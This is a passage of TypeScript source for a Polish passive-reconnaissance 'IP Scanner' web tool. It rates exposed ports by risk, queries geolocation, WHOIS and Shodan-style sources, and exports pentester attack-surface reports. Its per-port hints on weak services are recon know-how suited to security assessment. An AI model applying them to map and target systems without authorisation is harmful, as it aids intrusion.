  3000: { service: "Grafana/HTTP-alt", category: "Monitoring", risk: "medium", note: "często panel bez uwierzytelniania lub z domyślnym hasłem" },
  3128: { service: "Squid proxy", category: "Proxy / VPN", risk: "high", note: "otwarty proxy HTTP" },
  3260: { service: "iSCSI", category: "Pliki / udostępnianie", risk: "critical", note: "surowy dostęp do storage — sprawdź, czy targety wymagają CHAP i nie są dostępne anonimowo" },
  3306: { service: "MySQL", category: "Bazy danych / cache", risk: "critical", note: "baza nigdy nie powinna być publiczna" },
  3389: { service: "RDP", category: "Zdalny dostęp", risk: "high", note: "częsty cel brute force i ransomware" },
  4369: { service: "Erlang EPMD", category: "DevOps / orkiestracja", risk: "high", note: "ujawnia węzły RabbitMQ/Elixir" },
  4500: { service: "IPsec NAT-T", category: "Proxy / VPN", risk: "low", note: "brama VPN — potwierdź produkt i wersję (np. ike-scan), sprawdź obsługę IKEv1/aggressive mode" },
  5000: { service: "HTTP-alt", category: "Web / aplikacja", risk: "low", note: "aplikacja web lub usługa rejestru — sprawdź panel i czy wymaga uwierzytelnienia" },
  5060: { service: "SIP", category: "Poczta / komunikacja", risk: "medium", note: "sprawdź rejestrację i nadużycia telefoniczne" },
  5061: { service: "SIP TLS", category: "Poczta / komunikacja", risk: "low", note: "SIP w TLS" },
  5432: { service: "PostgreSQL", category: "Bazy danych / cache", risk: "critical", note: "baza nigdy nie powinna być publiczna" },
  5555: { service: "ADB", category: "Zdalny dostęp", risk: "critical", note: "Android Debug Bridge — pełna kontrola nad urządzeniem" },
  5601: { service: "Kibana", category: "Monitoring", risk: "high", note: "często bez uwierzytelniania ujawnia logi" },
  5672: { service: "RabbitMQ", category: "DevOps / orkiestracja", risk: "high", note: "kolejka komunikatów — sprawdź gościa i vhosty" },
  5900: { service: "VNC", category: "Zdalny dostęp", risk: "critical", note: "często bez hasła lub ze słabym hasłem" },
  5901: { service: "VNC-1", category: "Zdalny dostęp", risk: "critical", note: "drugi serwer VNC" },
  5984: { service: "CouchDB", category: "Bazy danych / cache", risk: "critical", note: "sprawdź anonimowy dostęp i tryb „admin party” (brak uwierzytelnienia konta admina)" },
  6000: { service: "X11", category: "Zdalny dostęp", risk: "high", note: "otwarty serwer X ujawnia pulpit" },
  6379: { service: "Redis", category: "Bazy danych / cache", risk: "critical", note: "często bez hasła — możliwe zapisywanie plików" },
  6443: { service: "Kubernetes API", category: "DevOps / orkiestracja", risk: "high", note: "sprawdź anonimowy dostęp i RBAC" },
  7001: { service: "WebLogic", category: "Aplikacja / Java", risk: "high", note: "sprawdź konsolę administracyjną i wersję" },
  8000: { service: "HTTP-alt", category: "Web / aplikacja", risk: "low", note: "aplikacja web lub panel deweloperski" },
  8009: { service: "AJP", category: "Aplikacja / Java", risk: "high", note: "AJP przed Tomcatem — sprawdź CVE-2020-1938 (Ghostcat); port nie powinien być wystawiony publicznie" },
  8080: { service: "HTTP-alt", category: "Web / aplikacja", risk: "low", note: "aplikacja web, proxy lub panel administracyjny" },
  8081: { service: "HTTP-alt", category: "Web / aplikacja", risk: "low", note: "aplikacja web lub panel" },
  8086: { service: "InfluxDB", category: "Bazy danych / cache", risk: "high", note: "baza time-series — sprawdź uwierzytelnianie" },
  8088: { service: "HTTP-alt", category: "Web / aplikacja", risk: "low", note: "aplikacja web" },
  8090: { service: "HTTP-alt", category: "Web / aplikacja", risk: "low", note: "aplikacja web" },
  8161: { service: "ActiveMQ mgmt", category: "DevOps / orkiestracja", risk: "high", note: "konsola administracyjna z domyślnymi kontami" },
  8200: { service: "HashiCorp Vault", category: "DevOps / orkiestracja", risk: "medium", note: "magazyn sekretów — sprawdź tryb seal/unseal" },
  8443: { service: "HTTPS-alt", category: "Web / aplikacja", risk: "low", note: "aplikacja web lub panel administracyjny" },
  8500: { service: "Consul", category: "DevOps / orkiestracja", risk: "high", note: "sprawdź ACL i anonimowy dostęp do katalogu" },
  8501: { service: "HTTP-alt", category: "Web / aplikacja", risk: "low", note: "często Streamlit lub panel" },
  8600: { service: "Consul DNS", category: "DNS / infrastruktura", risk: "low", note: "DNS serwisowy Consula" },
  8883: { service: "MQTT TLS", category: "Aplikacja / IoT", risk: "low", note: "MQTT w TLS" },
  8888: { service: "HTTP-alt", category: "Web / aplikacja", risk: "low", note: "aplikacja web lub panel" },
  9000: { service: "HTTP-alt", category: "Web / aplikacja", risk: "low", note: "aplikacja web lub panel" },
  9042: { service: "Cassandra", category: "Bazy danych / cache", risk: "critical", note: "baza nigdy nie powinna być publiczna" },
  9090: { service: "Prometheus", category: "Monitoring", risk: "medium", note: "metryki mogą ujawniać topologię i sekrety" },
  9092: { service: "Kafka", category: "DevOps / orkiestracja", risk: "high", note: "sprawdź anonimowy dostęp do topiców" },
  9093: { service: "Alertmanager", category: "Monitoring", risk: "medium", note: "panel Alertmanagera — często bez uwierzytelnienia; sprawdź Silences i konfigurację odbiorców alertów" },
  9200: { service: "Elasticsearch", category: "Bazy danych / cache", risk: "critical", note: "często bez uwierzytelniania ujawnia wszystkie indeksy" },
  9300: { service: "Elasticsearch transport", category: "Bazy danych / cache", risk: "critical", note: "wewnętrzny transport klastra" },
  9418: { service: "Git", category: "DevOps / orkiestracja", risk: "high", note: "anonimowy protokół git — sprawdź repozytoria" },
  9443: { service: "HTTPS-alt", category: "Web / aplikacja", risk: "low", note: "aplikacja web lub panel administracyjny" },
  10000: { service: "Webmin", category: "Zdalny dostęp", risk: "high", note: "panel administracyjny hosta" },
  10250: { service: "Kubelet", category: "DevOps / orkiestracja", risk: "high", note: "sprawdź anonimowy dostęp i wykonywanie w kontenerach" },
  11211: { service: "Memcached", category: "Bazy danych / cache", risk: "high", note: "otwarty cache może ujawniać dane sesji" },
  15672: { service: "RabbitMQ mgmt", category: "DevOps / orkiestracja", risk: "high", note: "konsola administracyjna — sprawdź domyślne konto guest" },
  27017: { service: "MongoDB", category: "Bazy danych / cache", risk: "critical", note: "często bez uwierzytelniania — pełny dostęp do danych" },
  27018: { service: "MongoDB shard", category: "Bazy danych / cache", risk: "critical", note: "węzeł klastra MongoDB" },
  61616: { service: "ActiveMQ", category: "DevOps / orkiestracja", risk: "high", note: "broker komunikatów — sprawdź uwierzytelnianie" },
};
// Zachowujemy zgodność z resztą kodu, która korzysta z mapy numer → nazwa.
const PORT_SERVICES: Record<number, string> = {};
for (const [port, meta] of Object.entries(PORT_META)) PORT_SERVICES[Number(port)] = meta.service;
function portInfo(port: number): PortMeta {
  return PORT_META[port] || { service: PORT_SERVICES[port] || "nieznana", category: "Inne", risk: "info", note: "nietypowy port — zidentyfikuj usługę ręcznie (nmap -sV --version-all) i zweryfikuj bannerem" };
}
function portLabel(port: number): string {
  const meta = portInfo(port);
  return `${port}/${meta.service}`;
}
const PORT_RISK_ORDER: PortRisk[] = ["critical", "high", "medium", "low", "info"];
const PORT_RISK_LABEL: Record<PortRisk, string> = { critical: "🔴 krytyczne", high: "🟠 wysokie", medium: "🟡 średnie", low: "🟢 niskie", info: "⚪ informacyjne" };
async function jinaText(url: string, timeoutMs = CONFIG.JINA_TIMEOUT_MS): Promise<string | null> {
  const key = url;
  const cached = scanCache.jina.get(key);
  if (cached) return cached;
  const pending = (async () => {
    const raw = await getText(`https://r.jina.ai/${url}`, timeoutMs);
    if (!raw) return null;
    if (/Warning: Target URL returned error/i.test(raw)) return null;
    if (/AbuseAlleviationError|Anonymous access to domain|"code"\s*:\s*(?:4\d\d|5\d\d)/i.test(raw.slice(0, 600))) return null;
    const marker = raw.indexOf("Markdown Content:");
    const body = marker >= 0 ? raw.slice(marker + "Markdown Content:".length).trim() : raw.trim();
    return body || null;
  })();
  scanCache.jina.set(key, pending);
  return pending;
}
const WIDE_CARD_TITLES = [
  "🎯 Podsumowanie celu", "🎯 Podsumowanie celu — na żywo", "🗺️ Attack surface — dla pentestera", "🧭 Priorytety (dane pasywne)",
  "🚪 Otwarte porty — interpretacja", "🎯 CVE — priorytetyzacja (CVSS / EPSS / KEV)",
  "🛡️ AlienVault OTX — reputacja IP", "🛡️ AlienVault OTX — domena", "Shodan InternetDB",
  "🛰️ RIPEstat — historia routingu BGP", "🛰️ BGPView — prefix / upstreams / IX",
  "🧭 DNS — adresy hostów MX / NS / CNAME", "🌐 crt.sh — subdomeny (CT)",
  "🌐 HackerTarget — subdomeny", "🔎 Subdomeny — DNS brute (common)",
  "⚠️ Subdomeny — takeover / punkty wejścia", "📜 Certyfikaty (CT) — certspotter",
  "📜 TLS — certyfikat (crt.sh)", "📚 Well-known — konfiguracje i assety",
  "📡 DNS SRV — odkryte usługi", "📡 DNS HTTPS / TLSA",
  "📧 Poczta domeny — SPF, DMARC, DKIM i TLS", "📧 Infrastruktura e-mail / SaaS",
  "🎯 CVE dopasowane do aplikacji (CPE→NVD/CIRCL)",
  "🗓️ End-of-Life / aktualność wersji (endoflife.date)", "🧩 WordPress — aktualność wtyczek / motywów", "🔐 AXFR — transfer strefy DNS",
  "📚 Wayback Machine — historia URL", "🌐 RDAP — domena",
  "🕸️ HackerTarget — linki / punkty wejścia", "🛡️ IPQuery — ryzyko / sieć",
  "🛡️ StopForumSpam — spam / abuse", "🧅 Tor — relay / exit",
];
function buildCardElement(c: Card): HTMLElement {
  const card = document.createElement("div");
  card.className = "card";
  if (c.title === "🌐 DNS — rekordy domeny") card.classList.add("dns-card");
  if (c.title === "🛡️ DNSBL — blacklisty IP / domeny") card.classList.add("dnsbl-card");
  if (c.title === "🤖 robots.txt / security.txt") card.classList.add("robots-card");
  if (c.title === "🧩 Aplikacje / technologie i wersje") card.classList.add("tech-card");
  if (c.title === "🧩 Nagłówki HTTP / aplikacja") card.classList.add("http-header-card");
  if (WIDE_CARD_TITLES.includes(c.title)) card.classList.add("wide-card");
  if (c.title === "🧭 Priorytety (dane pasywne)") card.classList.add("priority-card");
  if (c.title === "🗺️ Attack surface — dla pentestera") card.classList.add("surface-card");
  if (c.title === "Mapa") {
    card.innerHTML = `<h3>${esc(c.title)}</h3>` + c.rows.map(r => `<div class="map">${r.v}</div>`).join("");
  } else {
    card.innerHTML = `<h3>${esc(c.title)}</h3>` + c.rows.map(r => {
      const isPlainRow = /^(📋 Podsumowanie wykonawcze|🗂️ Inwentarz celu|DNS, subdomeny i TLS|Podatności i exploity)/.test(r.k);
      const cls = c.title.includes("Attack surface") ? (isPlainRow ? " row-plain" : /Burp|Arsenał|Playbook|Komendy terminalowe/i.test(r.k) ? " row-tool" : /Podatności|exploit/i.test(r.k) ? " row-vuln" : /Podsumowanie|Inwentarz|Dowody|Kolejność|Rekomendacje|Metodologia/i.test(r.k) ? " row-head" : /DNS|subdomen|TLS/i.test(r.k) ? " row-dns" : /OSINT|reputac|BGP|RPKI|Peering/i.test(r.k) ? " row-osint" : "") : "";
      return `<div class="row${cls}"><span class="key">${esc(r.k)}</span><span class="val">${r.html ? r.v : esc(r.v)}</span></div>`;
    }).join("");
  }
  if (c.title === "🗺️ Attack surface — dla pentestera" || c.title === "🧭 Priorytety (dane pasywne)" || c.title === "🔗 CVE — źródła i PoC") {
    const strip = (html: string) => { const d = document.createElement("div"); d.innerHTML = html; return d.textContent || ""; };
    const reportText = () => `${c.title}\nŹródło: IP Scanner — dane pasywne (OSINT/rejestry publiczne)\nData wygenerowania: ${new Date().toISOString().slice(0, 19).replace("T", " ")} UTC\n\n` + c.rows.map(r => `${r.k}: ${r.html ? strip(r.v) : r.v}`).join("\n");
    const wrap = document.createElement("div");
    const btn = document.createElement("button");
    btn.type = "button"; btn.className = "copy-report-btn"; btn.textContent = "📋 Kopiuj raport tekstowy";
    btn.addEventListener("click", () => {
      const text = reportText();
      const done = () => { btn.textContent = "✓ Skopiowano raport"; setTimeout(() => { btn.textContent = "📋 Kopiuj raport tekstowy"; }, 2500); };
      if (navigator.clipboard?.writeText) navigator.clipboard.writeText(text).then(done, done);
      else { const ta = document.createElement("textarea"); ta.value = text; document.body.appendChild(ta); ta.select(); try { document.execCommand("copy"); } catch {} ta.remove(); done(); }
    });
    const dl = document.createElement("button");
    dl.type = "button"; dl.className = "copy-report-btn"; dl.textContent = "⬇ Pobierz raport (.txt)";
    dl.addEventListener("click", () => {
      const blob = new Blob([reportText()], { type: "text/plain;charset=utf-8" });
      const a = document.createElement("a");
      a.href = URL.createObjectURL(blob); a.download = "raport-pentesterski.txt"; a.click();
      setTimeout(() => URL.revokeObjectURL(a.href), 1000);
    });
    const mdBtn = document.createElement("button");
    mdBtn.type = "button"; mdBtn.className = "copy-report-btn"; mdBtn.textContent = "⬇ Pobierz raport (.md)";
    mdBtn.addEventListener("click", () => {
      const toMd = (html: string) => html.replace(/<br\s*\/?>/gi, "\n").replace(/<a[^>]*href="([^"]*)"[^>]*>(.*?)<\/a>/gi, (_m, url, label) => `[${String(label).replace(/<[^>]+>/g, "")}](${String(url).replace(/&amp;/g, "&")})`).replace(/<[^>]+>/g, "").replace(/&amp;/g, "&").replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&quot;/g, '"').replace(/&#39;/g, "'");
      const mdText = `# ${c.title}\n\n> Źródło: IP Scanner — dane pasywne (OSINT/rejestry publiczne)  \n> Data wygenerowania: ${new Date().toISOString().slice(0, 19).replace("T", " ")} UTC\n\n` + c.rows.map(r => `## ${r.k}\n\n${r.html ? toMd(r.v) : r.v}\n`).join("\n");
      const blob = new Blob([mdText], { type: "text/markdown;charset=utf-8" });
      const a = document.createElement("a");
      a.href = URL.createObjectURL(blob); a.download = "raport-pentesterski.md"; a.click();
      setTimeout(() => URL.revokeObjectURL(a.href), 1000);
    });
    const htmlBtn = document.createElement("button");
    htmlBtn.type = "button"; htmlBtn.className = "copy-report-btn"; htmlBtn.textContent = "⬇ Pobierz raport (.html)";
    htmlBtn.addEventListener("click", () => {
      const body = c.rows.map(r => `<h2>${esc(r.k)}</h2><div>${r.html ? r.v.replace(/\n/g, "<br>") : esc(r.v).replace(/\n/g, "<br>")}</div>`).join("");
      const doc = `<!doctype html><html lang="pl"><head><meta charset="utf-8"><title>${esc(c.title)}</title><style>body{font-family:system-ui,sans-serif;margin:24px;line-height:1.5;color:#111}h1{font-size:20px}h2{margin-top:20px;font-size:15px}code{background:#eee;padding:1px 4px}a{color:#0b5cad}</style></head><body><h1>${esc(c.title)}</h1><p>Źródło: IP Scanner — dane pasywne (OSINT/rejestry publiczne)<br>Data wygenerowania: ${new Date().toISOString().slice(0, 19).replace("T", " ")} UTC</p>${body}</body></html>`;
      const blob = new Blob([doc], { type: "text/html;charset=utf-8" });
      const a = document.createElement("a");
      a.href = URL.createObjectURL(blob); a.download = "raport-pentesterski.html"; a.click();
      setTimeout(() => URL.revokeObjectURL(a.href), 1000);
    });
    wrap.append(btn, dl, mdBtn, htmlBtn); card.prepend(wrap);
    card.addEventListener("click", ev => {
      const cmdBtn = (ev.target as HTMLElement).closest(".cmd-copy") as HTMLButtonElement | null;
      if (!cmdBtn) return;
      const txtCmd = cmdBtn.dataset.cmd || "";
      const doneCmd = () => { const orig = cmdBtn.textContent; cmdBtn.textContent = "✓"; setTimeout(() => { cmdBtn.textContent = orig; }, 1600); };
      if (navigator.clipboard?.writeText) navigator.clipboard.writeText(txtCmd).then(doneCmd, doneCmd);
      else { const ta = document.createElement("textarea"); ta.value = txtCmd; document.body.appendChild(ta); ta.select(); try { document.execCommand("copy"); } catch {} ta.remove(); doneCmd(); }
    });
  }
  return card;
}
function renderCards(cards: Card[]) {
  const root = $("#results");
  root.innerHTML = "";
  for (const c of cards) root.appendChild(buildCardElement(c));
}
function asnNumber(asn?: string): string { return (asn || "").replace(/^AS/i, "").trim(); }
function dash(v: unknown): string {
  const s = asStr(v);
  return s ?? "—";
}
function ingestGeo(f: Facts, g: {
  city?: unknown; region?: unknown; countryCode?: unknown; countryName?: unknown;
  lat?: unknown; lon?: unknown; timezone?: unknown; postal?: unknown; continent?: unknown;
  asn?: unknown; org?: unknown; isp?: unknown;
}) {
  f._geoSources = (f._geoSources || 0) + 1;
  voteCountry(f, g.countryCode, g.countryName);
  voteCity(f, g.city);
  voteAsn(f, g.asn);
  setIfEmpty(f, "region", asStr(g.region));
  setIfEmpty(f, "timezone", asStr(g.timezone));
  setIfEmpty(f, "postal", asStr(g.postal));
  setIfEmpty(f, "continent", asStr(g.continent));
  const lat = asNum(g.lat), lon = asNum(g.lon);
  if (f.lat == null && lat != null && lon != null) { f.lat = lat; f.lon = lon; }
  const org = asStr(g.org);
  if (org) { setIfEmpty(f, "org", org); setIfEmpty(f, "asnName", org.replace(/^AS\d+\s+/, "")); }
  setIfEmpty(f, "isp", asStr(g.isp));
}
const CATEGORY_ORDER: Array<[RegExp, number]> = [
  [/AlienVault|Shodan|Tor|DNSBL|StopForumSpam|IPQuery|ipapi\.is|ryzyko|Aplikacje|technologie|WordPress|Nagłówki HTTP|WhatWeb|punkty wejścia|CVE|CPE|Porty/i, 1],
  [/BGPView|RIPEstat|Team Cymru|PeeringDB|ip\.guide|RIPE|BGP/i, 3],
  [/RDAP|WHOIS/i, 4],
  [/Wayback|E-mail|Infrastruktura e-mail|Certyfikaty|TLS|robots|Subdomeny|Domena|DNS|SRV|Well-known|AXFR|End-of-Life|EOL|security\.txt/i, 5],
  [/geolokalizacja|ipinfo|ipwho|ipapi\.co|ipapi\.is|seeip|freeipapi|ipwhois|iplocate|ip2c|Mapa|myip|Źródła geo/i, 6],
];
function categorize(cards: Card[]): Card[] {
  return cards.slice().sort((a, b) => {
    const ra = CATEGORY_ORDER.find(([re]) => re.test(a.title))?.[1] ?? 99;
    const rb = CATEGORY_ORDER.find(([re]) => re.test(b.title))?.[1] ?? 99;
    return ra - rb || a.title.localeCompare(b.title);
  });
}
async function probeGeo(ip: string, facts: Facts, out: Card[]) {
  const sourceRows: Card[] = [];
  const enc = encodeURIComponent(ip);
  const jobs: Array<Promise<void>> = [
    (async () => {
      const d = await getJson(`https://ipapi.co/${enc}/json/`);
      if (!d || d.error) return;
      ingestGeo(facts, {
        city: d.city, region: d.region, countryCode: d.country_code, countryName: d.country_name,
        lat: d.latitude, lon: d.longitude, timezone: d.timezone, postal: d.postal,
        continent: d.continent_code, asn: d.asn, org: d.org,
      });
      sourceRows.push({ title: "ipapi.co — geolokalizacja", rows: [
        { k: "IP", v: dash(d.ip) }, { k: "Miasto", v: dash(d.city) },
        { k: "Region", v: dash(d.region) },
        { k: "Kraj", v: countryLabel(d.country_code, d.country_name) || "—" },
        { k: "Kod pocztowy", v: dash(d.postal) },
        { k: "Lat/Lon", v: `${dash(d.latitude)}, ${dash(d.longitude)}` },
        { k: "Strefa czasowa", v: dash(d.timezone) },
        { k: "ASN", v: dash(d.asn) }, { k: "Organizacja", v: dash(d.org) },
        { k: "Waluta", v: dash(d.currency) }, { k: "Języki", v: dash(d.languages) },
      ]});
    })(),
    (async () => {
      const d = await getJson(`https://ipwho.is/${enc}`);
      if (!d?.success) return;
      ingestGeo(facts, {
        city: d.city, region: d.region, countryCode: d.country_code, countryName: d.country,
        lat: d.latitude, lon: d.longitude, timezone: d.timezone?.id || d.timezone,
        continent: d.continent, asn: d.connection?.asn, org: d.connection?.org, isp: d.connection?.isp,
      });
      sourceRows.push({ title: "ipwho.is", rows: [
        { k: "IP", v: dash(d.ip) }, { k: "Typ", v: dash(d.type) },
        { k: "Kontynent", v: dash(d.continent) },
        { k: "Kraj", v: countryLabel(d.country_code, d.country) || "—" },
        { k: "Region", v: dash(d.region) }, { k: "Miasto", v: dash(d.city) },
        { k: "Lat/Lon", v: `${dash(d.latitude)}, ${dash(d.longitude)}` },
        { k: "Flaga", v: dash(d.flag?.emoji) }, { k: "EU", v: String(d.is_eu) },
        { k: "ASN", v: dash(d.connection?.asn) },
        { k: "Org", v: dash(d.connection?.org) },
        { k: "ISP", v: dash(d.connection?.isp) },
        { k: "Domena", v: dash(d.connection?.domain) },
      ]});
    })(),
    (async () => {
      const d = await getJson(`https://ipinfo.io/${enc}/json`);
      if (!d?.ip && !d?.city && !d?.org) return;
      const [lat, lon] = String(d.loc || "").split(",").map((x: string) => Number(x));
      const asn = extractAsn(d.org);
      ingestGeo(facts, {
        city: d.city, region: d.region, countryCode: d.country, countryName: d.country,
        lat, lon, timezone: d.timezone, postal: d.postal, asn, org: d.org, isp: d.org,
      });
      sourceRows.push({ title: "ipinfo.io", rows: [
        { k: "IP", v: dash(d.ip) }, { k: "Miasto", v: dash(d.city) },
        { k: "Region", v: dash(d.region) }, { k: "Kraj", v: countryLabel(d.country) || "—" },
        { k: "Lokalizacja", v: dash(d.loc) }, { k: "Org", v: dash(d.org) },
        { k: "Hostname", v: dash(d.hostname) },
        { k: "Strefa czasowa", v: dash(d.timezone) },
      ]});
      if (d.hostname) setIfEmpty(facts, "ptr", asStr(d.hostname));
    })(),
    (async () => {
      const d = await getJson(`https://api.seeip.org/geoip/${enc}`);
      if (!d) return;
      ingestGeo(facts, {
        city: d.city, region: d.region, countryCode: d.country_code, countryName: d.country,
        lat: d.latitude, lon: d.longitude, timezone: d.timezone, asn: d.asn, org: d.organization,
      });
      sourceRows.push({ title: "seeip.org", rows: [
        { k: "IP", v: dash(d.ip) },
        { k: "Kraj", v: countryLabel(d.country_code, d.country) || "—" },
        { k: "Region", v: dash(d.region) }, { k: "Miasto", v: dash(d.city) },
        { k: "Lat/Lon", v: `${dash(d.latitude)}, ${dash(d.longitude)}` },
      ]});
    })(),
    (async () => {
      const d = await getJson(`https://ipwhois.app/json/${enc}`);
      if (!d || d.success === false) return;
      ingestGeo(facts, {
        city: d.city, region: d.region, countryCode: d.country_code, countryName: d.country,
        lat: d.latitude, lon: d.longitude, timezone: d.timezone, asn: d.asn, org: d.org, isp: d.isp,
      });
      sourceRows.push({ title: "ipwhois.app", rows: [
        { k: "IP", v: dash(d.ip) },
        { k: "Kraj", v: countryLabel(d.country_code, d.country) || "—" },
        { k: "Miasto", v: dash(d.city) }, { k: "ISP", v: dash(d.isp) },
        { k: "Org", v: dash(d.org) }, { k: "ASN", v: dash(d.asn) },
      ]});
    })(),
    (async () => {
      const d = await getJson(`https://freeipapi.com/api/json/${enc}`);
      if (!d) return;
      ingestGeo(facts, {
        city: d.cityName, region: d.regionName, countryCode: d.countryCode, countryName: d.countryName,
        lat: d.latitude, lon: d.longitude, timezone: d.timeZone, asn: d.asn, org: d.asnOrganization,
      });
      sourceRows.push({ title: "freeipapi.com", rows: [
        { k: "IP", v: dash(d.ipAddress) },
        { k: "Kraj", v: countryLabel(d.countryCode, d.countryName) || "—" },
        { k: "Miasto", v: dash(d.cityName) }, { k: "ASN", v: dash(d.asn) },
        { k: "Org", v: dash(d.asnOrganization) },
      ]});
    })(),
    (async () => {
      const d = await getJson(`https://api.iplocate.io/api/lookup/${enc}`);
      if (!d) return;
      ingestGeo(facts, {
        city: d.city, region: d.subdivision || d.region, countryCode: d.country_code, countryName: d.country,
        lat: d.latitude, lon: d.longitude, timezone: d.time_zone, postal: d.postal_code,
        asn: d.asn?.asn ?? d.asn, org: d.asn?.name ?? d.organization,
      });
      sourceRows.push({ title: "iplocate.io", rows: [
        { k: "IP", v: dash(d.ip) },
        { k: "Kraj", v: countryLabel(d.country_code, d.country) || "—" },
        { k: "Miasto", v: dash(d.city) },
        { k: "ASN", v: dash(d.asn?.asn ?? d.asn) },
        { k: "Org", v: dash(d.asn?.name ?? d.organization) },
      ]});
    })(),
  ];
  await Promise.allSettled(jobs);
  const cv = consensus(facts._countryVotes);
  const av = consensus(facts._asnVotes);
  const city = consensus(facts._cityVotes);
  out.push({ title: "🌍 Geolokalizacja — konsensus", rows: [
    { k: "Źródła OK", v: String(facts._geoSources || 0) },
    { k: "Kraj", v: cv.top ? `${countryLabel(cv.top)} (${cv.count}/${cv.total})` : "—" },
    { k: "Inne kraje", v: cv.others.filter(([, c]) => c >= 1).slice(0, 4).map(([k, c]) => `${k}(${c})`).join(", ") || "—" },
    { k: "Miasto", v: city.top ? `${city.top} (${city.count}/${city.total})` : dash(facts.city) },
    { k: "Region", v: dash(facts.region) },
    { k: "Kontynent", v: dash(facts.continent) },
    { k: "Lat/Lon", v: facts.lat != null && facts.lon != null ? `${facts.lat}, ${facts.lon}` : "—" },
    { k: "Strefa czasowa", v: dash(facts.timezone) },
    { k: "Kod pocztowy", v: dash(facts.postal) },
    { k: "ASN (głosy)", v: av.top ? `AS${av.top} (${av.count}/${av.total})` : "—" },
    { k: "Org / ISP", v: [facts.asnName || facts.org, facts.isp].filter(Boolean).join(" · ") || "—" },
  ]});
  if (facts.lat != null && facts.lon != null) {
    const lat = facts.lat, lon = facts.lon;
    out.push({ title: "Mapa", rows: [{ k: "OSM", v: `<iframe src="https://www.openstreetmap.org/export/embed.html?bbox=${lon-0.5},${lat-0.5},${lon+0.5},${lat+0.5}&layer=mapnik&marker=${lat},${lon}"></iframe>` }] });
  }
  out.push(...sourceRows);
}
async function probeRdap(ip: string, facts: Facts, out: Card[]) {
  const d = await getJson(`https://rdap.org/ip/${encodeURIComponent(ip)}`);
  if (d) {
    const rows: Row[] = [];
    if (d.handle) { rows.push({ k: "Handle", v: d.handle }); facts.rdapHandle = d.handle; }
    if (d.name) { rows.push({ k: "Nazwa", v: d.name }); facts.rdapName = d.name; }
    if (d.type) { rows.push({ k: "Typ", v: d.type }); facts.rdapType = d.type; }
    if (d.startAddress) { rows.push({ k: "Zakres od", v: d.startAddress }); facts.ipRangeStart = d.startAddress; }
    if (d.endAddress) { rows.push({ k: "Zakres do", v: d.endAddress }); facts.ipRangeEnd = d.endAddress; }
    if (d.country) { rows.push({ k: "Kraj", v: countryLabel(d.country) || d.country }); voteCountry(facts, d.country); }
    const cidr = Array.isArray(d.cidr0_cidrs) ? d.cidr0_cidrs.map((c: any) => `${c.v4prefix || c.v6prefix}/${c.length}`).join(", ") : "";
    if (cidr) { rows.push({ k: "CIDR", v: cidr }); setIfEmpty(facts, "networkCidr", cidr.split(",")[0].trim()); }
    const ents = (d.entities || []).map((e: any) => {
      const roles = (e.roles || []).join("/");
      return `${e.handle || "?"}${roles ? ` [${roles}]` : ""}`;
    }).filter(Boolean);
    if (ents.length) rows.push({ k: "Encje", v: ents.join(", ") });
    for (const ev of d.events || []) if (ev.eventAction) rows.push({ k: ev.eventAction, v: String(ev.eventDate || "") });
    const remarks = (d.remarks || []).flatMap((r: any) => r.description || []).filter(Boolean);
    if (remarks.length) rows.push({ k: "Uwagi", v: remarks.slice(0, 5).join(" · ") });
    if (rows.length) out.push({ title: "RDAP / WHOIS", rows });
  }
  const ripe = await getJson(`https://stat.ripe.net/data/whois/data.json?resource=${encodeURIComponent(ip)}`);
  const records: any[] = ripe?.data?.records || [];
  const rows: Row[] = [];
  for (const block of records) {
    for (const r of block || []) {
      const key = r.key ?? r.type ?? "info";
      const val = Array.isArray(r.value) ? r.value.join(", ") : (r.value ?? "");
      if (!val) continue;
      rows.push({ k: String(key), v: String(val) });
      if (key === "netname") setIfEmpty(facts, "rdapName", String(val));
      if (key === "country") voteCountry(facts, val);
      if (String(key).toLowerCase().includes("abuse")) facts.abuse = uniq([...(facts.abuse || []), String(val)]);
    }
  }
  if (rows.length) out.push({ title: "RIPE Stat WHOIS", rows: rows.slice(0, 40) });
}
async function probeIp2c(ip: string, facts: Facts, out: Card[]) {
  const txt = await getText(`https://ip2c.org/${encodeURIComponent(ip)}`);
  if (!txt) return;
  const parts = txt.split(";");
  if (parts[0] !== "1") return;
  voteCountry(facts, parts[1], parts[3]);
  out.push({ title: "ip2c.org", rows: [
    { k: "Kod (2)", v: dash(parts[1]) }, { k: "Kod (3)", v: dash(parts[2]) },
    { k: "Nazwa kraju", v: dash(parts[3]) },
  ]});
}
type ShodanTagMeta = { info: string; risk?: "critical" | "high" | "medium" | "low" | "info" };
const SHODAN_TAG_INFO: Record<string, ShodanTagMeta> = {
  cloud: { info: "host w chmurze (Shodan klasyfikuje zakres jako cloud)" },
  database: { info: "wykryto usługę bazy danych", risk: "high" },
  eol: { info: "wykryta wersja oznaczona jako end-of-life", risk: "high" },
  honeypot: { info: "Shodan podejrzewa honeypot / pułapkę", risk: "medium" },
  iot: { info: "urządzenie IoT lub embedded", risk: "medium" },
  ipmi: { info: "eksponowany interfejs IPMI (zarządzanie sprzętem)", risk: "critical" },
  malware: { info: "historyczne sygnały malware / C2", risk: "high" },
  "open-dir": { info: "otwarty listing katalogu", risk: "medium" },
  proxy: { info: "otwarty proxy lub usługa pośrednicząca", risk: "medium" },
  router: { info: "urządzenie sieciowe / router", risk: "medium" },
  "self-signed": { info: "certyfikat self-signed", risk: "medium" },
  starttls: { info: "usługa obsługuje STARTTLS" },
  ssl: { info: "usługa TLS/SSL" },
  tor: { info: "węzeł Tor", risk: "high" },
  vpn: { info: "usługa VPN" },
  vuln: { info: "Shodan oznaczył podatny banner", risk: "high" },
  compromised: { info: "host oznaczony jako przejęty / zainfekowany", risk: "critical" },
  c2: { info: "sygnał command-and-control", risk: "critical" },
  scanner: { info: "host prowadzi skanowanie / rekonesans", risk: "medium" },
  screenshot: { info: "Shodan ma zrzut ekranu usługi" },
  hosting: { info: "zakres hostingu / data center" },
  mail: { info: "usługa poczty" },
  dns: { info: "usługa DNS" },
  webcam: { info: "kamera IP", risk: "high" },
  "eol-os": { info: "system operacyjny po end-of-life", risk: "high" },
  devops: { info: "narzędzie DevOps / orkiestracji", risk: "medium" },
  ics: { info: "system przemysłowy (ICS/SCADA)", risk: "high" },
  "doublepulsar": { info: "sygnał DoublePulsar / implant NSA", risk: "critical" },
  "eol-product": { info: "produkt po end-of-life", risk: "high" },
  "uncommon": { info: "nietypowa konfiguracja", risk: "low" },
};
/** Typowe komendy weryfikacyjne dla usług — używane w kartach portów i attack surface. */
const PORT_TEST_HINTS: Record<string, string> = {
